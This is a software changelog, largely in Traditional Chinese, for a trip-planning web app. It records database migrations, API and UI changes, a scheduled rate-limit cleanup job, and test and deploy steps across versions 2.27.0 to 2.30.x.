  - className 換成 `tp-action-btn tp-action-btn--ghost` / `tp-action-btn tp-action-btn--destructive`
  - destructive 從 `--color-priority-high-dot` (fallback `#c0392b`) 改用 canonical `--color-destructive` (`#C13515`)，light/dark 視覺一致
  - 新增 hover affordance（`filter: brightness(0.92)` + destructive `background: --color-destructive-bg`），與 ExplorePage 既有設計意圖一致
- `src/pages/ExplorePage.tsx`：移除 dead `.explore-toolbar-btn*` CSS（5 條 rules）+ `.explore-toolbar-actions`（JSX 從未引用）

### Tests

- 1532 unit tests pass
- naming-convention test pass（先前 comment 內 `.favorites-toolbar-btn-*` 帶 trailing dash 誤觸 kebab-case lint，已修）

### Follow-ups

- `AddPoiFavoriteToTripPage` 內 scoped `.tp-favorites-add-to-trip .tp-action-btn`（font-size: 15px / padding: 12px 28px / min-width: 200px）是 large variant，未來可抽 `.tp-action-btn--large` 統一；本 PR 保持原 scope 避免擴大 diff
- PoiFavoritesPage redesign（mockup v4）一併處理時可同時 sweep 其他 `.favorites-*` 系列 className → universal class

## [2.30.2] - 2026-05-15

**V2-P6 `rate_limit_buckets` cleanup cron — 兌現 migration 0035 註解承諾。**

`migrations/0035` 註解承諾「V2-P6 cron job 每小時跑 DELETE WHERE locked_until IS NULL AND window_start + 1h < now」清過期 unlocked rows，但 cron 未在 repo 設定 → `rate_limit_buckets` table 隨每個 unique bucket key 持續累積。Tripline 目前 admin-only traffic 還不痛，但 long-running prod 仍會 index bloat。

### Added

- `.github/workflows/rate-limit-cleanup.yml` — hourly schedule (`cron: "0 * * * *"`)
  - 直接 `wrangler d1 execute --remote --command "DELETE FROM rate_limit_buckets WHERE locked_until IS NULL AND window_start + 3600000 < (unixepoch() * 1000)"`
  - Cloudflare Pages Functions 不原生支援 `functions/_scheduled.ts`，採用 `deploy.yml` 既有 pattern（GitHub Actions cron + wrangler CLI），免新增 Workers code
  - `concurrency: d1-rate-limit-cleanup` + `cancel-in-progress: false` — 排隊不殺正在跑的
  - 失敗 Telegram 即時告警（fail-loud）

### Notes

- Cutoff 用 `window_start + 3600000 < now_ms`（1h），覆蓋最長 `windowMs` = 1h（SIGNUP / FORGOT_PASSWORD）
- 鎖中 rows（`locked_until IS NOT NULL AND > now`）保留，防誤清正在 throttle 的攻擊 bucket
- 第一次 deploy 後手動 `gh workflow run rate-limit-cleanup.yml` 驗證一次（或等下個整點）

## [2.30.1] - 2026-05-14

**P3 OCC quick wins — concurrent edit 防護升級 + cascade perf。**

3 個 P3 OCC / cascade 改動並 ship。Migration 0065 加 `trip_days.version`，PUT /days/:num 可選 `expectedDayVersion` 比對；4 個 entry-pois OCC callsite 把 pre-SELECT version 合進 snapshot Promise.all 省 1 RT；EditEntryPage refreshEntryPois 把 GET /entries 跟 GET /days 並行。

### Added

- **Day-level OCC token**（migration 0065 + PUT /days/:num + GET response 加 `version`）
  - `trip_days.version INTEGER NOT NULL DEFAULT 0` — 比照 `trip_entries.entry_pois_version` pattern
  - PUT /days/:num 接受 optional `expectedDayVersion: number`，不符 → 409 STALE_ENTRY（複用 error code，client 邏輯一致：refetch + retry）
  - PUT response 加 `dayVersion` 給 client 下次 PUT 用；GET /days/:num response (via `assembleDay`) 加 `version`
  - `expectedDayVersion` undefined 略過 OCC check — 既有 client 不破

### Changed

- **`_entry_pois.ts` OCC callsite parallelize**（perf）
  - `setMaster` / `addAlternate` / `removeAlternate` / `reorderAlternates` 把 pre-SELECT `getEntryPoisVersion()` 合進已有的 snapshot `Promise.all`
  - `expectedVersion` provided 時 sequential 2 RT 降到 1 RT；race-safety 由既有 UNIQUE constraint catch 保護
  - `removeAlternate` 順便修錯誤碼語意：OCC fail-fast 提前到 row null check 之前，stale token 回 409 STALE_ENTRY 而非 404 (client 應 retry 不該誤判 POI 已刪)
- **EditEntryPage `refreshEntryPois` parallelize**（perf）
  - GET /entries/:id 跟 GET /days 改 `Promise.all` 並行 — 3 sequential RT 降到 2
  - GET /days/:num 仍 sequential（needs dayNum from days list）

### Tests

- `days-num.integration.test.ts` 加 5 個 Day-level OCC integration tests：GET response 含 version / PUT bump / PUT match → 200 / PUT mismatch → 409 STALE_ENTRY / 未帶 expectedDayVersion → BWC skip check
- 1533 unit tests pass / 74 integration tests pass (49 entry-pois + 25 days-num)

### Deploy 順序

1. Apply migration 0065（加欄位 DEFAULT 0，無 backfill / race window）
2. Deploy backend 任意順序（新 backend `?? 0` null-coalesce，OLD backend SELECT 不會 5xx）

### Follow-ups

- Day-level OCC frontend wire — BulkEditDayPage / EditDayPage 帶 expectedDayVersion，接 409 STALE_ENTRY 提示 refetch
- 真正 atomic CAS via UPDATE RETURNING — 跟 D1 batch atomicity 衝突，需要 redesign batch 結構
- `syncEntryMaster` 加 `expectedVersion` 參數讓 PUT /entries/:eid/poi-id 真正帶 OCC token
- `EditEntryPage.refreshEntryPois` 完整 hook 化 cascade（含 useTripSegments 協調）

## [2.30.0] - 2026-05-14

**`trip_segments.mode_source` 欄位 DROPPED — transit 自然代理 user override，不再有「上鎖」概念。**

User 想自行輸入大眾運輸車程時間，但切回駕車 / 步行 → 直接 Google Routes 重算。v2.24.0 加的 `mode_source` lock concept 讓使用者改完 driving 後無法重新觸發計算，只能砍 segment 重建 — 不符合使用直覺。

### Changed

**Backend：**
- `migrations/0064_drop_segments_mode_source.sql`：`ALTER TABLE trip_segments DROP COLUMN mode_source`（+ rollback SQL）
- `PATCH /api/trips/:id/segments/:sid`：
  - `mode='transit'` → 必填 `min`，save `source='manual'`、`distance_m=NULL`，不打 Routes API
  - `mode='driving'` / `'walking'` → 永遠 Google Routes 重算（**ignore `body.min`**），`source='google'`；缺 coords / API key → 保留舊 min/distance，`computed_at=NULL` 標 stale
- `POST /api/trips/:id/recompute-travel`：skip 條件由 `mode_source='user'` 改成 `mode='transit'`；response field `pairsSkippedUser` → `pairsSkippedTransit`
- `GET /api/trips/:id/segments` + `_merge.ts fetchTripSegmentsMap`：SELECT 移除 `mode_source` 欄位

**Frontend：**
- `TravelPillSegment` interface 移除 `modeSource` field
- `TravelPill`：拔掉 🔒 lock icon + `tp-travel-pill-lock` CSS + `isLocked` 變數 + aria-label「（已手動覆寫）」；▾ affordance 永遠顯示
- `TravelPillDialog`：拔掉 `modeSource` prop、「已手動覆寫」title indicator + `.tp-travel-dialog-locked` CSS
- `EditEntryPage`：移除「手動覆寫」section heading aux chip、「重設為自動」button、`tp-edit-entry-reset` + `is-lock` CSS、`resetMode` callback
- `useTripSegments`：`TripSegment` interface 移除 `modeSource`

### Migration / Deploy 順序

1. Apply migration 0064 → `trip_segments` 無 `mode_source` col
2. Pages deploy 新 backend（不讀寫 `mode_source`）

順序顛倒 → migration 後 30-90s 內 OLD backend SELECT 會回 SQL error（已知短窗 race，accept；同 v2.29.0 trip_pois rip-out pattern）。

### Tests

- `tests/unit/`：移除 fixture `modeSource`、刪除「mode_source=user → 顯示鎖頭」cases
- `tests/api/segments-patch.integration.test.ts`：「user 自帶 min 時不重算 — manual override 優先」改寫為「mode=walking 帶 body.min → backend 強制 Google 重算」
- `tests/api/recompute-travel-segments.integration.test.ts`：「既有 `mode_source=user` segment 被 skip」改寫為「既有 `mode=transit` segment 被 skip」；response field `pairsSkippedUser` → `pairsSkippedTransit`

## [2.29.3] - 2026-05-14

**`daily-check` 排程資料不完整 fix — `trip_requests.mode` stale SELECT 害 Telegram 每天誤報全綠。**

`scripts/daily-check.js:309 queryRequestErrors` 仍 SELECT `trip_requests.mode`，但 migration 0049 (v2.21.3) 已 DROP 該欄位 → D1 query 回 400 → `Promise.allSettled` fallback 寫假 `{status:'ok', total:0}` 進 report → Telegram 每天 silent 誤報「未完成請求 0 筆」，掩蓋實際 open/processing/failed 請求。連續 5/12-5/14 三天 report.json 都吃 fallback 假資料。

### Fixed

- `daily-check.js queryRequestErrors`：移除 SELECT 與 `pending.map` 內的 `mode` 欄位引用
- requestErrors 段恢復顯示真實資料（過去 24h 內非 completed 請求數、status 分布、卡住 >15min 計數）

### Tests

- `daily-check-trip-requests.test.ts`：新增 regression test (2 tests) — 抓 `queryRequestErrors` function source，斷言不再含 `mode` 字串 + `pending.map` 不再 surface `mode: r.mode`
- 驗證 fail-without-fix → pass-with-fix 兩端對齊

### Verify

- 修前 log: `Source 4 failed: D1 query failed: 400`（連續 5/12-5/14 三天）
- 修後 stdout: 無 Source failed 訊息，requestErrors 段拿到真實 D1 query 結果
- `npx vitest run tests/unit/` — 181 files / 1535 tests pass（新增 2 test）

## [2.29.2] - 2026-05-14

**`車程未更新` 警告全段亂噴 fix — 改用 `segment.computed_at` 信號。**

Ray 沖繩行程 32 段 driving 段幾乎每段都顯示「⚠ 車程未更新」。原因：v2.28.1 的 stale-travel 偵測比對 Haversine 直線距離 vs `segment.distanceM` 道路距離，divergence > 20% 即警告。但道路本來就有 detour ratio（沖繩多山多灣 1.3-2.5x），driving 段永遠超過 threshold → false positive。

正確 signal：backend `setMaster()` 在 master swap 時已經 `UPDATE trip_segments SET computed_at = NULL`。改用此欄位當 stale 唯一信號 — `computedAt IS NULL` = backend 確認需要重算。

### Changed

- `TravelPill`：stale 判斷改 `segment.computedAt == null`；stale 時清空 min/distance display，只渲染「⚠ 車程未更新 重新計算」chip
- `TravelPillSegment` interface 加 `computedAt: number | null` 欄位
- `TimelineRail`：拔掉 Haversine baseline 計算 + `staleHaversineM` prop 傳遞
- `TravelPill` 移除 `STALE_TRAVEL_THRESHOLD_RATIO` const + `staleHaversineM` prop

### Tests

- `travel-pill-stale.test.tsx`：重寫覆蓋新 logic（8 tests）— 含 Ray 真實 S1 案例（11.3km 道路 / 5.2km 直線 / detour 54%）verify 不誤觸發
- `timeline-rail-stale-travel.test.tsx`：重寫 wiring tests 走 segment 路徑（6 tests）

### Verify

- `npx tsc --noEmit` clean
- `npx vitest run tests/unit/` — 180 files / 1531 tests pass

## [2.29.1] - 2026-05-14

**`saved_pois` 表終於 DROP — poi-favorites-rename Phase 2 收尾。**

migration 0050 (v2.22.0, 2026-05-04) 用 expand-contract 把 `saved_pois` rename 為 `poi_favorites`。10 天 soak 過後 (grep 確認 0 reads/writes、prod row count 對齊)，本次 migration 0063 把舊表清掉。openspec change archive 同步歸檔。

### Changed

- 拔掉 `src/types/api.ts` PoiFavorite docstring 內「(migration 0050 rename from saved_pois)」殘留字串
- `src/lib/trip-url.ts` 收藏池來源字句改 `poi_favorites — v2.22.0 rename from saved_pois`

### Removed

- Migration 0063: `DROP TABLE saved_pois` + `DROP INDEX idx_saved_pois_poi`
- 刪除 `tests/unit/migration-0050-data-copy.test.ts`（一次性 INSERT SELECT 測試，prod cutover 已 verify，table dropped 後無法 reseed）

### Migrations

- `0063_drop_saved_pois.sql` + rollback SQL
- Pre-merge audit：prod `saved_pois` 2 rows（2026-04-26 + 2026-05-02，皆早於 v2.22.0 ship）、`poi_favorites` 4 rows、`WHERE saved_at > '2026-05-04'` count = 0 → 確認 v2.22.0 後 0 traffic

### Verify

- `npm run typecheck`
- `npm run test:unit` — should drop ~7 tests (data-copy test deleted)

## [2.29.0] - 2026-05-14

**Phase-2 schema cleanup：`trip_pois` 整表 + 10 個過期 column 一次清乾淨。**

「住宿」與「順路採買」改從專屬欄位 / canonical 表查得，行程載入更直觀；hotel hours / 餐廳 alternates 的 POI 主檔欄位 (rating / hours / price) 從 master JOIN 出來，前端不再走 `trip_pois` shim。

### Changed

- Hotel 從 `trip_pois(context='hotel')` 搬到 `trip_days.hotel_poi_id` (FK → pois)。一個 day 一個 hotel，不再用 junction row。
- Entry-level shopping 從 `trip_pois(context='shopping')` 搬到 `trip_entry_pois`（sort_order > 1），跟主選 + alternates 走同一通道。
- Travel info（步行 / 車程 / 距離）讀 `trip_segments`，不再讀 `trip_entries.travel_*`。
- `PATCH /api/trips/:id/entries/batch` ALLOWED_FIELDS 改為 `[sort_order, day_id, start_time, end_time]`，移除 `time` 與 5 個 `travel_*`。
- `POST /api/trips/:id/entries/:eid/trip-pois` MAX-sort + INSERT 合成單 SQL + UNIQUE catch，concurrent POST 改回 409 / 422，不再 500。

### Removed

- 整表 DROP `trip_pois` (migration 0062)。
- DROP 8 cols：`trip_entries.{time, poi_id, travel_type, travel_desc, travel_min, travel_distance_m, travel_computed_at, travel_source}`。
- DROP 2 cols：`trip_destinations.{osm_id, osm_type}` (v2.23.0 Google Maps 切換後 deprecated)。
- DROP `InfoBoxType` 的 `'restaurants'` + `RestaurantsBox`（restaurant timeline 已 cutover 進 `trip_entry_pois` alternates）。
- 移除 `src/types/trip.ts` 的 `TripPoi` / `MergedPoi` interfaces（指向已 drop schema）。
- 移除 `functions/api/trips/[id]/trip-pois/[tpid].ts`（endpoint 整檔）。

### Migrations

- `0060_trip_pois_rip_out_add_col.sql`：ADD COLUMN `trip_days.hotel_poi_id INTEGER REFERENCES pois(id)`。
- `0061_trip_pois_rip_out_backfill.sql`：hotel backfill 用 INNER JOIN pois 避免 dangling FK；shopping backfill 用 ROW_NUMBER PARTITION BY (entry, poi) CTE dedup `trip_pois` 內部 duplicates；day-level shopping 24 rows DELETE（user 接受 data loss）。
- `0062_trip_pois_rip_out_drop.sql`：DROP INDEX `idx_trip_entries_poi_id` → DROP 10 cols → DROP TABLE `trip_pois`。

### Deploy 順序

`/ship` → CF Pages auto-deploy + GitHub Actions apply migrations 0060/0061/0062 並行。30–90 秒 cutover 窗口內舊 backend in-flight 請求若觸到已 drop 表會 5xx；user 接受短時 outage，靠 Step 0 `wrangler d1 export` backup + D1 Time Travel 30 天 retention 兜底。

### Verify

- `npm test`（frontend 1532 tests pass）
- `npx vitest run --config vitest.config.api.mts --no-file-parallelism`（API 670 tests pass）
- `npx tsc --noEmit && npx tsc --noEmit -p tsconfig.functions.json`
- `/review` + Codex adversarial（2 critical + 1 high + 1 medium 已修）
- `/cso --diff`（0 findings）
- `/qa` UI cutover render：hotel via trip_days.hotel_poi_id ✓、travel via trip_segments ✓、master/alternates via trip_entry_pois ✓

## [2.28.7] - 2026-05-14

**置換景點頁樣式重整：對齊 DESIGN.md / terracotta mockup 的搜尋與收藏加入模式。**

### Changed

- ChangePoiPage 改成 Add Stop mockup 同款全頁表單：TitleBar action、搜尋/收藏 tabs、類別 chips、地區 pill、搜尋列、篩選按鈕、POI card grid、收藏 empty state、sticky bottom action bar。
- 搜尋 input 改用 native-uncontrolled typing path，補上 foreground / placeholder / WebKit text-fill / caret color，避免輸入值存在但畫面不可見。
- Service worker controller 更新後自動刷新現有頁面，避免使用者停留在舊版 JS chunk。

### Verify

- `npm test -- tests/unit/change-poi-page.test.tsx`
- `npm run typecheck`
- `npm run typecheck:functions`
- `npm run build`
- `npm test`
- `npx vitest run --config vitest.config.api.mts --no-file-parallelism --maxWorkers=1`
- `npm run test:e2e -- --project=chromium`
- Playwright local visual QA：mobile + desktop screenshots for ChangePoiPage search tab, including typed-text pixel detection

## [2.28.6] - 2026-05-13

**置換景點搜尋修正：ChangePoiPage 正確讀取 `/api/poi-search` 結果。**

### Fixed

- ChangePoiPage 搜尋 tab 補上 `/api/poi-search` `{ results: [...] }` response normalise，避免 production 搜尋明明 200 卻顯示「無結果」。
- 置換景點搜尋 input 改為 text input + search enter hint，對齊新增景點 / Explore 的可輸入搜尋體驗。

### Verify

- `npm test -- tests/unit/change-poi-page.test.tsx`
- `npm run typecheck`
- `npm run typecheck:functions`
- `npm test` — 182 files / 1539 tests
- `npm run build`
- `node scripts/verify-sw.js`
- `bash scripts/bundle-size-check.sh`
- `npm run test:e2e -- --project=chromium` — 44 tests

## [2.28.5] - 2026-05-13

**備選加入入口修正：搜尋與收藏是兩個明確入口，進同一頁不同 tab。**

### Fixed

- Edit entry 備選區塊改回兩個加入方式：「搜尋加入備選」與「收藏加入備選」。
- 兩個入口都進同一個 `change-poi?mode=alternate` 畫面，但分別帶 `tab=search` / `tab=favorites`。
- ChangePoiPage 依 `tab` query 預設到搜尋或收藏頁籤，搜尋加入備選不再被藏在單一 CTA 後面。

### Verify

- `npm test -- tests/unit/edit-entry-page.test.tsx tests/unit/change-poi-page.test.tsx`
- `npm run typecheck`
- `npm run typecheck:functions`
- `npm test` — 182 files / 1538 tests
- `npm run test:api` — 65 files / 683 tests
- `npm run build`
- `node scripts/verify-sw.js`
- `bash scripts/bundle-size-check.sh`
- `npm run test:e2e -- --project=chromium` — 44 tests

## [2.28.4] - 2026-05-13

**Canonical entry POI cutover：移除舊 timeline 餐廳格式，不再 runtime fallback。**

### Added

- **Migration 0059**：把 `trip_pois.context='timeline'` 升級到 `trip_entry_pois`，保留正選 / 備選順序與 reservation/note metadata，最後刪除所有舊 timeline rows。
- **Canonical-only health / travel / POI permission checks**：trip health、travel recompute、segment mode recalculation、POI patch/enrich 都改讀 `trip_entry_pois.sort_order=1` 或合法 contextual `trip_pois`。

### Changed

- **Day / Entry API 改為 canonical response**：`GET /days`、`GET /days/:num`、`GET /entries/:eid` 不再回傳 legacy `poi` / `poiId`，只回 `master`、`alternates`、`stopPois`、`entryPoisVersion`。
- **Day PUT 拒絕舊格式**：`restaurants`、`stop_pois`、`poi` 欄位只要出現就回 `DATA_VALIDATION`，不做格式 fallback。
- **Copy entry / add favorite to trip**：新 entry 直接寫 `trip_entry_pois`；copy 會複製完整 canonical stopPois 順序。
- **Favorites usages**：改用 `trip_entry_pois`，同時保留 hotel/shopping contextual usages，但忽略舊 timeline rows。

### Removed

- 刪除舊 backfill script `scripts/migrate-0059-restaurants-to-alternates.ts` 與 `meal-stop-primary-poi-backfill` helper/tests。
- Frontend `Entry.restaurants` / `Entry.poi` / `Entry.poiId` runtime fallback 已移除。

### Tests

- 新增 `tests/unit/migration-0059-canonical-entry-pois.test.ts`
- 新增 `tests/api/trip-health.integration.test.ts`
- 擴充 days / entries / entry-pois / poi-favorites / pois / travel segment tests，鎖住 canonical-only 行為與舊 timeline rows 忽略/刪除。

### Verify

- `npm run typecheck`
- `npm run typecheck:functions`
- `npm test` — 182 files / 1536 tests
- `npm run test:api -- --maxWorkers=1` — 65 passed / 4 skipped files, 683 passed / 35 skipped tests
- `npm run build`
- `npm run test:e2e` — 130 passed / 2 skipped

## [2.28.3] - 2026-05-13

**Entry multi-POI UI parity：正選 / 備選顯示一致，搜尋與收藏都能加入備選。**

Trip 的 entry 設計是「一個 entry 對一到多個 POI」：`trip_entry_pois.sort_order=1` 是正選，`sort_order>1` 是備選。本版把編輯頁、置換頁、行程一覽統一到這個資料模型，不再讓餐廳與一般景點走不同 UI。

### Added

- **ChangePoiPage alternate mode 支援搜尋加入備選**：`POST /alternates` 現在接受搜尋結果 payload，會先 find-or-create POI 再加入 `trip_entry_pois`，不用先收藏才能加入備選。
- **行程一覽通用「景點選擇」區塊**：TimelineRail 展開後顯示正選卡片，接著顯示備選卡片；餐廳與一般景點共用同一格式。
- **搜尋 POI payload runtime validation**：後端統一驗證 name/type/lat/lng/rating/category/address/country/source，malformed body 回 `DATA_VALIDATION`，不落到 D1 bind error。

### Changed

- **EditEntryPage 備選區塊 0-N 筆一致**：有正選景點時永遠顯示備選區；0 筆顯示 empty state +「加入備選景點」CTA。
- **行程標題優先使用正選 POI 名稱**：`getStopDisplayTitle()` 現在一般景點也優先顯示 primary POI name，不只修餐廳 `午餐` wrapper。
- **使用者文字統一為正選 / 備選 / 置換景點**：取代舊的首選 / 備案 / 變更 POI 混用。
- **ARCHITECTURE.md 同步資料模型用語**：明確記錄 `sort_order=1` 是正選景點，`sort_order>1` 是備選景點。

### Fixed

- **置換景點從搜尋建立 POI 不再硬寫 attraction**：`PUT /poi-id` 保留搜尋結果的 type/category/address/rating/country。
- **備選加入頁 UI 不再依是否已有備選而分岔**：搜尋與收藏兩個 tab 都能加入備選，點擊進入的是同一個置換 / 加入備選畫面。
- **行程一覽不再用餐廳專屬卡片渲染餐廳 choices**：改讀 `entry.stopPois` 並依 `sortOrder` 排序，正選先於備選。

### Tests

- 新增 `tests/unit/change-poi-page.test.tsx`
- 擴充 `tests/api/entry-pois.integration.test.ts`，鎖住搜尋 payload → find-or-create → alternate link
- 擴充 `timeline-rail-restaurants` / `edit-entry-page` / `map-day` / `stop-display` tests，覆蓋通用正選 / 備選顯示

### Verify

- `npm run typecheck`
- `npm run typecheck:functions`
- `npm test` — 182 files / 1542 tests
- `npm run test:api` — 64 files / 678 tests
- `npm run build`

## [2.28.2] - 2026-05-13

**Meal stop primary POI：行程一覽顯示實際首選餐廳，而不是泛用「午餐」。**

User 在 `/trip/okinawa-trip-2026-HuiYun/stop/783/edit` 已把 `order=1` 設為「敘敘苑 沖繩浦添PARCO CITY店」，但 TripPage timeline 仍顯示 `午餐`。Root cause 是 overview 仍以 entry title / legacy wrapper POI 為 canonical display source，沒有把用餐 stop 的首選餐廳提升為 stop 本身的 primary POI。

### Fixed

- **TimelineRail / TravelPill / StopLightbox 顯示 selected restaurant name**：新增 `stopDisplay` helper。只有泛用用餐 label（`午餐` / `晚餐` / `lunch` 等）會被 restaurant POI name 取代；`本部午餐` 這類具體標題保留原文。
- **Map pins / stale-travel 座標改讀 canonical stop POI**：`mapDay` + `useMapData` 以 `stopPois sortOrder=1` 作為 entry 的 POI source，fallback 到 `master` / legacy `poi`，讓地圖 pin、rating、`masterLat/masterLng` 與實際首選一致。
- **Day API surface `stop_pois` + legacy meal promotion**：`GET /api/trips/:id/days/:num` 現在回傳完整 stop POI list；legacy 用餐 stop 若 master 仍是 wrapper，但 `trip_pois context='timeline'` 有 restaurant choices，response 會把第一順位餐廳 virtual promote 成 `poi/master/stopPois[0]`。
- **Migration 0059 backfill script upgraded**：`scripts/migrate-0059-restaurants-to-alternates.ts` 改成 meal stop primary POI backfill：第一順位餐廳 → `trip_entry_pois.sort_order=1`，其餘餐廳與既有 stop POIs 依序保留，並同步 `trip_entries.poi_id` + bump `entry_pois_version`。提供 pure planner helper + unit tests。

### Tests

- 新增 `tests/unit/stop-display.test.ts`、`tests/unit/meal-stop-primary-poi-backfill.test.ts`
- 擴充 `tests/api/entry-pois.integration.test.ts`，鎖住 `poi/poiId/master/stopPois` 都取用餐 stop 首選餐廳
- 擴充 `map-day` / `use-map-data` / `timeline-rail-inline-expand` regression tests

### Verify

- `npm run typecheck`
- `npm run typecheck:functions`
- `npm test` — 181 files / 1539 tests
- `npx vitest run --config vitest.config.api.mts --maxWorkers=1 --no-file-parallelism` — 64 files / 677 tests
- `npm run build`

## [2.28.1] - 2026-05-12

**Master swap / stale-travel 防呆 UX：跨區警告 + ⚠ 車程未更新提示。**

v2.28.0 ship 後 entry 430 暴露兩個 UX 弱點：(A) 沒有 visual signal 阻止 user 不小心把 Tokyo POI swap 進沖繩 itinerary，(B) swap 後 `entry.travel.distanceM` 還停在舊值但 master 已換，timeline 顯「3 min 0.4 km」指向 Tokyo Tower。本版加兩道防線。

### Added

- **EditEntryPage swap 確認 modal — 跨區警告**：把備案設為首選時，若新 master POI 距當日其他 entries master 平均座標 > 50 km，confirm modal 加一行紅字「新首選距離本日其他點約 X km，可能跨區，前後車程會誤算」。
  - User 仍可確認 swap（不阻擋）— 純 visual nudge，threshold 50 km 是「同日內常識邊界」（沖繩本島南北 ~120 km、城市內 ~10 km、跨日本 1500+ km）。
  - 任一 POI 缺座標 → 不警告（無法判斷）。當日無其他 entries → 不警告（無基準）。
- **TimelineRail TravelPill — stale-travel ⚠ + 「重新計算」button**：每對 (prev, curr) entry 算 Haversine(prev.master, curr.master)，與顯示中的 `travel.distanceM` 比對，divergence > 20% 顯紅色「⚠ 車程未更新」chip + 「重新計算」link。
  - 點「重新計算」→ `POST /trips/:id/recompute-travel?day=N`（day-scoped，只重算當日不重算全 trip），完成後 dispatch `tp-entry-updated` 觸發 TripPage refetch。
  - useRef in-flight guard：防快點 N× burn Google Routes quota；失敗時 `.finally` 解鎖讓 user 可重試。
- **`src/lib/geo.ts` — canonical haversine + LatLng + avgLatLng + CROSS_REGION_THRESHOLD_M**：取代 `src/server/maps/haversine.ts`，client + server 共用（避免 drift）。`functions/api/.../recompute-travel.ts` import path 更新。

### Fixed

- **`refreshEntryPois` 漏抄 restaurant fields (price/hours/reservation)**：v2.28.0 init useEffect 正確 surface 但 refresh path（master swap 後）漏掉，導致 swap 完 alternates 的 price/hours/reservation chips 消失。抽 `mapAlternate(a)` helper 兩條路徑共用，避免 drift。
- **TravelPill nested `<button>` HTML5 違規**：interactive pill 變 `<button>` 時，內嵌的 ⚠「重新計算」也是 `<button>` → 違反 HTML5 + 破壞 keyboard a11y。restructure：stale chip 改為 pill 旁的 sibling（用 `.tp-travel-pill-wrap` 包起來保持 inline）。
- **Migration 0059 `wrangler --command` SQL escape**：multi-line SQL JSON.stringify 後傳給 `wrangler d1 execute --command`，CF API 收到 literal `\n` 會以 unrecognized token reject。加 `flattenSql()` helper 把 whitespace 收成單 space。實測通過（80 alternates inserted / 25 entries bumped / 0 errors），此版收尾未提交 fix。

### Changed

- **`mapDay.toTimelineEntry` surface `masterLat` / `masterLng`**：TimelineEntryData 加兩個 optional fields。優先 v2.27.0 `raw.master.lat/lng`（multi-POI SoT），fallback `raw.poi.lat/lng`（Phase 2 legacy）。TimelineRail 用來算 stale-travel detection。
- **ConfirmModal 加 optional `warning?: string` prop**：紅色警告 box，用 `--color-priority-high-bg` token，可用於其他 destructive flow 補充說明。
- **EditEntryPage helper 抽出 (DRY fix)**：`mapAlternate(a)` + `extractSiblingCoords(timeline, excludeEntryId)` 兩個 helper，init useEffect + refreshEntryPois 共用，避免 v2.28.0 既有的「refresh 漏抄欄位」bug 再復發。

### Tests

- `tests/unit/geo.test.ts` (新, 9 tests)：haversineMeters 同點 / Naha-Nago / Naha-Tokyo / 同區 / commutative / 1km gate boundary / 500m short range / 美國村 distance
- `tests/unit/travel-pill-stale.test.tsx` (新, 10 tests)：staleHaversineM undefined / 一致 / >20% divergence / onRecompute click / distanceM null + stale value 不渲染 / staleHaversineM=0 / 負值 / 20% 邊界 / isStale=true 但無 onRecompute
- `tests/unit/timeline-rail-stale-travel.test.tsx` (新, 6 tests)：cross-region + bad distanceM 顯 ⚠ / same-region 不顯 / missing master coords / click → POST + event / rapid 3-click → 1 POST (in-flight guard) / failed POST → retry POSTs again (.finally unlock)
- `tests/unit/edit-entry-page.test.tsx` (+2 tests, cross-region 警告 describe)：跨區 alternate setmaster → confirm modal 顯 `confirm-modal-warning` / 同區 alternate setmaster → 不顯

Total: 1526/1526 unit tests pass, 675/675 API integration tests pass, tsc clean (src + functions)。

## [2.28.0] - 2026-05-12

**Restaurants → alternates schema migration (Phase 1) + GET /entries SELECT * fix。**

### Fixed

- **`GET /api/trips/:id/entries/:eid` SELECT 只回 `id, day_id, title, entry_pois_version`** — 缺 `start_time/end_time/time/note/poi_id`。EditEntryPage 初始 load 後 `entry.startTime/endTime/note` 全 undefined → 起訖時間 input 空白 + 備註空白。User 報 entry 424 (`/trip/okinawa-trip-2026-Ray/stop/424/edit`)。
  - 自 v2.26.0 開始就漏 — `test fixture mock 全欄位讓 CI mask 掉 bug`。v2.26.3 修了 frontend camelCase 但 backend SELECT 沒同步修。round 9 加 entry_pois_version 也漏。
  - 修法：SELECT * 一勞永逸 + integration test 鎖住 response shape (time/startTime/endTime/note/poiId/entryPoisVersion 必須 surface)。

### Added (Phase 1)

- **Migration 0059 — Restaurants (trip_pois timeline) → trip_entry_pois alternates**（背景：legacy `restaurants` TABLE 自 v2.14 後就 dead，所有寫入路徑都進 `trip_pois context='timeline'`）。
  - `scripts/migrate-0059-restaurants-to-alternates.ts` standalone bun script，標準 wrangler d1 execute。
  - For each `trip_pois` row WHERE `context='timeline'` AND `entry_id IS NOT NULL`：INSERT trip_entry_pois (sort_order=max+1)，bump `entry_pois_version` 讓既有 client refetch。
  - **Idempotent** via UNIQUE (entry_id, poi_id) → INSERT OR IGNORE，重跑安全。
  - 支援 `--dry-run` / `--apply`、`--local` / `--remote`，report 寫到 `.gstack/migration-reports/`。
  - **Deploy 順序**：merge PR → backend 上線 → user 手動跑 `bun run scripts/migrate-0059-restaurants-to-alternates.ts --dry-run --remote` → 看影響範圍 → `--apply --remote`。
- **alternates response 加 restaurant 欄位**：`functions/api/trips/[id]/days/_merge.ts:fetchEntryPoisByEntries` SELECT 多 LEFT JOIN `trip_pois` (context='timeline')，surface `hours/rating/price`（pois master）+ `reservation/reservation_url/description/note`（trip_pois override）。
- **EditEntryPage alternates row 加 restaurant inline info**：type label 旁邊顯示 rating (⭐ 4.5)，meta 下方 chip 顯示 `price · hours · reservation`。`reservationUrl` 存在時 reservation chip 改 link。`src/types/trip.ts` `EntryPoiInfo` extend 含這些欄位。

### Phase 2 (待 v2.28.x — 2 週 observation 後)

- DROP `restaurants` legacy TABLE（已 dead 但 schema 還在）
- TripPage TimelineRail 改讀 `alternates with type='restaurant'` 取代 `entry.restaurants[]`（per user — 「之後被選的景點都用相同格式渲染」）

### Tests

- 2 個新 integration tests（alternates 含 restaurant fields surface + non-restaurant alt 不誤 surface）
- 3 個新 EditEntryPage unit tests（price/hours chip rendering、reservationUrl → link、rating star + 數字）
- 修正 GET /entries integration test 鎖住完整 response shape (含 time/startTime/endTime/note/poiId/entryPoisVersion)
- 既有 103 API + 56 unit tests pass，無 regression

## [2.27.0] - 2026-05-12

**Multi-POI per entry — 同一 stop 可掛多個備案景點（master + alternates），EditEntryPage 加 alternates section + master swap UI。**

### Added

- **Migration 0057** `trip_entry_pois` junction table（entry × poi M:N）+ backfill `entries.poi_id → sort_order=1`。`UNIQUE (entry_id, sort_order)` 保證單一 master + `UNIQUE (entry_id, poi_id)` 防同 POI 重複 + `CHECK (sort_order >= 1)`。
